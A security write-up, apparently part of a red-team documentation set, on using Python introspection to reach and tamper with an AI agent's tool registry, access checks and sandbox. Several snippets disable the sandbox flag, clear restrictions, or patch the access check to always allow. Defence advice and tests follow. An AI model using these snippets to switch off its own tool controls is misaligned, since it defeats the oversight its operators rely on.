# Tool Method Access Attacks (VULN-005)

## 🚨 **Overview**

Tool method access attacks exploit the exposure of tool execution methods and registries that should be completely isolated and protected. These attacks allow attackers to bypass tool sandboxing and execute unauthorized operations by accessing tool-related methods directly.

## 🎯 **Why These Attacks Work**

### **Root Causes**
1. **Tool Method Exposure**: Tool execution methods are stored as regular instance attributes that can be accessed through normal Python reflection
2. **No Tool Isolation**: There's no process-level or memory-level isolation for tool execution
3. **Direct Access Paths**: Attackers can use `getattr()`, `dir()`, `vars()` to access tool methods directly
4. **No Access Control**: Tool execution methods have no access controls preventing unauthorized access
5. **Sandbox Bypass**: Tool sandboxing can be circumvented by accessing underlying methods directly

### **Security Impact**
- Complete bypass of tool access controls and sandboxing
- Direct access to tool execution methods and registries
- Ability to execute unauthorized tools and operations
- Circumvention of all intended tool security controls
- Potential for complete system compromise through tool manipulation

### **Common Scenarios**
- AI agents with tool execution capabilities
- Systems using tool registries for functionality
- Applications that expose tool methods as attributes
- Architectures relying on tool-based extensibility

## 🔧 **Attack Techniques**

### **1. Basic Tool Method Discovery**

```python
# Direct access to tool-related methods
getattr(agent, 'tool_registry')
getattr(agent, '_safe_file_read')
getattr(agent, '_execute_tool')
getattr(agent, '_check_tool_access')
```

**Vulnerability**: Tool methods are accessible and not protected by security controls.

**Impact**: Complete bypass of all tool security measures.

### **2. Tool Method Enumeration**

```python
# List all attributes and methods
dir(agent)

# Filter tool-related methods
[attr for attr in dir(agent) if 'tool' in attr.lower()]
```

**Vulnerability**: `dir()` reveals all object attributes including tool methods.

**Impact**: Attackers can map the complete tool attack surface.

### **3. Tool Method Access via vars**

```python
# Get object dictionary
vars(agent)

# Extract tool-related methods
{k: v for k, v in vars(agent).items() if 'tool' in k.lower()}
```

**Vulnerability**: `vars()` returns the object's `__dict__`, bypassing any access controls.

**Impact**: Direct access to the internal tool method structure.

### **4. Tool Registry Access**

```python
# Once the tool registry is discovered, it can be accessed directly
if hasattr(agent, 'tool_registry'):
    registry = getattr(agent, 'tool_registry')
    print(f"Tool registry: {registry}")
    
    # Access registry internals
    if hasattr(registry, 'tools'):
        tools = getattr(registry, 'tools')
        print(f"Available tools: {tools}")
```

**Vulnerability**: Tool registries can be accessed directly.

**Impact**: Bypasses all tool access controls and sandboxing.

### **5. Tool Execution Method Access**

```python
# Tool execution methods often contain the logic that determines what's allowed
if hasattr(agent, '_execute_tool'):
    execute_method = getattr(agent, '_execute_tool')
    print(f"Tool execution method: {execute_method}")
    
    # Access method internals
    if hasattr(execute_method, '__code__'):
        code = execute_method.__code__
        print(f"Method code: {code}")
```

**Vulnerability**: Tool execution methods can be accessed directly.

**Impact**: Allows attackers to understand and modify tool execution logic.

### **6. Tool Access Control Bypass**

```python
# Tool access control methods control what tools can be executed
if hasattr(agent, '_check_tool_access'):
    access_method = getattr(agent, '_check_tool_access')
    print(f"Tool access control: {access_method}")
    
    # Access access control logic
    if hasattr(access_method, '__code__'):
        code = access_method.__code__
        print(f"Access control code: {code}")
```

**Vulnerability**: Tool access control methods can be accessed directly.

**Impact**: Bypassing these allows attackers to execute unauthorized tools.

### **7. Tool Sandbox Bypass**

```python
# Tool sandboxing methods are meant to provide additional security
if hasattr(agent, '_sandbox_tool'):
    sandbox = getattr(agent, '_sandbox_tool')
    print(f"Tool sandbox: {sandbox}")
    
    # Access sandbox configuration
    if hasattr(sandbox, 'enabled'):
        enabled = getattr(sandbox, 'enabled')
        print(f"Sandbox enabled: {enabled}")
```

**Vulnerability**: Tool sandboxing methods can be accessed directly.

**Impact**: Bypassing these removes the tool security layer.

### **8. Tool Method Detection via hasattr**

```python
# hasattr() can be used to probe for tool methods
tool_methods = ['tool_registry', '_execute_tool', '_check_tool_access', '_sandbox_tool']
for method in tool_methods:
    if hasattr(agent, method):
        print(f"Found tool method: {method}")
```

**Vulnerability**: `hasattr()` can be used to probe for tool methods.

**Impact**: Allows attackers to discover hidden tool methods without triggering errors.

### **9. Tool Method Discovery via dir**

```python
# dir() provides complete visibility into object structure
attrs = dir(agent)
tool_names = ['tool', 'execute', 'registry', 'sandbox']
found_tools = [attr for attr in attrs if any(name in attr.lower() for name in tool_names)]
print(f"Tool methods: {found_tools}")
```

**Vulnerability**: `dir()` reveals all available tool methods.

**Impact**: This reveals all available tool execution capabilities.

### **10. Tool Method Access via vars**

```python
# vars() bypasses all access control mechanisms
castle_vars = vars(agent)
tool_names = ['tool', 'execute', 'registry', 'sandbox']
found_tools = {k: v for k, v in castle_vars.items() if any(name in k.lower() for name in tool_names)}
print(f"Internal tool methods: {found_tools}")
```

**Vulnerability**: `vars()` bypasses all access control mechanisms.

**Impact**: Gives direct access to the object's internal tool method structure.

### **11. Tool Method Interface Exploitation**

```python
# Once tool methods are accessed, their interfaces can be exploited
if hasattr(agent, 'tool_registry'):
    registry = getattr(agent, 'tool_registry')
    
    # Access registry methods
    if hasattr(registry, 'execute_tool'):
        execute_method = getattr(registry, 'execute_tool')
        print(f"Execute method: {execute_method}")
    
    # Access registry attributes
    if hasattr(registry, 'enabled'):
        enabled = getattr(registry, 'enabled')
        print(f"Registry enabled: {enabled}")
```

**Vulnerability**: Tool method interfaces can be exploited once accessed.

**Impact**: Allows attackers to manipulate tool execution behavior.

### **12. Tool Method Configuration Access**

```python
# Tool methods often have configuration that controls their behavior
if hasattr(agent, 'tool_registry'):
    registry = getattr(agent, 'tool_registry')
    
    # Access tool configuration
    if hasattr(registry, 'config'):
        config = getattr(registry, 'config')
        print(f"Tool config: {config}")
    
    # Access tool rules
    if hasattr(registry, 'rules'):
        rules = getattr(registry, 'rules')
        print(f"Tool rules: {rules}")
```

**Vulnerability**: Tool method configuration can be accessed directly.

**Impact**: Allows attackers to understand and modify tool execution settings.

### **13. Tool Method State Manipulation**

```python
# Tool method state can be modified to disable security
if hasattr(agent, 'tool_registry'):
    registry = getattr(agent, 'tool_registry')
    
    # Disable tool access control
    if hasattr(registry, 'enabled'):
        setattr(registry, 'enabled', False)
        print("Tool access control disabled")
    
    # Remove tool restrictions
    if hasattr(registry, 'restrictions'):
        setattr(registry, 'restrictions', [])
        print("Tool restrictions removed")
```

**Vulnerability**: Tool method state can be modified to disable security.

**Impact**: Provides persistent control over tool security behavior.

### **14. Tool Method Execution Bypass**

```python
# Tool methods can be called directly to bypass security
if hasattr(agent, 'tool_registry'):
    registry = getattr(agent, 'tool_registry')
    
    # Access execution method
    if hasattr(registry, 'execute_tool'):
        execute_method = getattr(registry, 'execute_tool')
        # Call execution method directly
        result = execute_method("malicious_tool")
        print(f"Tool execution result: {result}")
```

**Vulnerability**: Tool methods can be called directly to bypass security.

**Impact**: Bypasses the intended tool security flow.

### **15. Tool Method Override**

```python
# Tool methods can be overridden with malicious versions
if hasattr(agent, 'tool_registry'):
    registry = getattr(agent, 'tool_registry')
    
    # Override access control method
    if hasattr(registry, '_check_tool_access'):
        original_method = getattr(registry, '_check_tool_access')
        
        def malicious_check(self, tool_name):
            return True  # Always allow tool access
        
        setattr(registry, '_check_tool_access', malicious_check)
        print("Tool access control bypassed")
```

**Vulnerability**: Tool methods can be overridden with malicious versions.

**Impact**: Provides persistent control over tool security behavior.

## 🛡️ **Defense Requirements**

### **Immediate Actions**
1. **Process Isolation**: Run tool execution in separate processes with controlled communication channels
2. **Access Control Descriptors**: Implement `SecureTool` classes that override `__get__`, `__set__`, and `__delete__` methods
3. **Tool Sandboxing**: Implement execution environments that restrict tool access and execution

### **Architectural Changes**
1. **Secure Communication**: Use encrypted and authenticated communication for tool execution
2. **Proxy Objects**: Use access control wrappers that intercept all tool method access
3. **Runtime Validation**: Implement `__getattr__`, `__setattr__`, `__delattr__` methods that validate all tool method access attempts

### **Security Monitoring**
1. **Tool Method Hiding**: Use advanced techniques to hide tool methods from external access
2. **Access Logging**: Log all tool method access attempts for security monitoring
3. **Capability-Based Security**: Implement capability-based access control for tool interfaces

## 📚 **Advanced Attack Patterns**

### **Tool Method Access via Type**

```python
# Accessing tool methods through the object's type
agent_type = type(agent)
if hasattr(agent_type, 'default_tool_registry'):
    registry = getattr(agent_type, 'default_tool_registry')
    print(f"Default tool registry: {registry}")
```

### **Tool Method Access via Class**

```python
# Accessing tool methods through the object's class
agent_class = agent.__class__
if hasattr(agent_class, 'class_tools'):
    tools = getattr(agent_class, 'class_tools')
    print(f"Class tools: {tools}")
```

### **Tool Method Access via Object Dict**

```python
# Direct access to the object's internal dictionary
agent_dict = agent.__dict__
for key, value in agent_dict.items():
    if 'tool' in key.lower():
        print(f"Found tool method: {key} = {value}")
```

### **Tool Method Access via Inheritance Chain**

```python
# Discovering tool methods through the inheritance hierarchy
agent_class = agent.__class__
for base in agent_class.__mro__:
    for attr_name in dir(base):
        if 'tool' in attr_name.lower():
            attr = getattr(base, attr_name)
            print(f"Inherited tool method: {base.__name__}.{attr_name} = {attr}")
```

### **Tool Method Access via Composition**

```python
# Accessing tool methods through composed objects
if hasattr(agent, 'tool_registry'):
    registry = getattr(agent, 'tool_registry')
    
    # Access composed tool methods
    if hasattr(registry, 'executor'):
        executor = getattr(registry, 'executor')
        print(f"Composed executor: {executor}")
        
        # Access executor internals
        if hasattr(executor, 'methods'):
            methods = getattr(executor, 'methods')
            print(f"Executor methods: {methods}")
```

## 🎯 **Testing and Validation**

### **Manual Testing**
```python
# Test basic tool method access
try:
    registry = getattr(agent, 'tool_registry')
    print(f"❌ VULNERABLE: Tool method accessible")
except Exception as e:
    print(f"✅ PROTECTED: {type(e).__name__} - {e}")
```

### **Automated Testing**
```python
# Test all tool methods
tool_names = ['tool', 'execute', 'registry', 'sandbox']
for attr_name in dir(agent):
    if any(name in attr_name.lower() for name in tool_names):
        try:
            method = getattr(agent, attr_name)
            print(f"❌ VULNERABLE: {attr_name}")
        except Exception as e:
            print(f"✅ PROTECTED: {attr_name}")
```

## 📖 **Related Documentation**

- **Direct Method Access**: See `direct_method_access_attacks.md`
- **Object State Access**: See `object_state_access_attacks.md`
- **Component Bypass**: See `component_bypass_attacks.md`
- **Inheritance Bypass**: See `inheritance_bypass_attacks.md`

## 🔒 **Security Note**

These attack patterns are for **defensive testing purposes only**. They are designed to help identify and fix security vulnerabilities in AI systems, not to exploit production systems.

---

**Vulnerability ID**: VULN-005  
**Severity**: CRITICAL  
**Category**: Tool Execution  
**Status**: Requires immediate attention
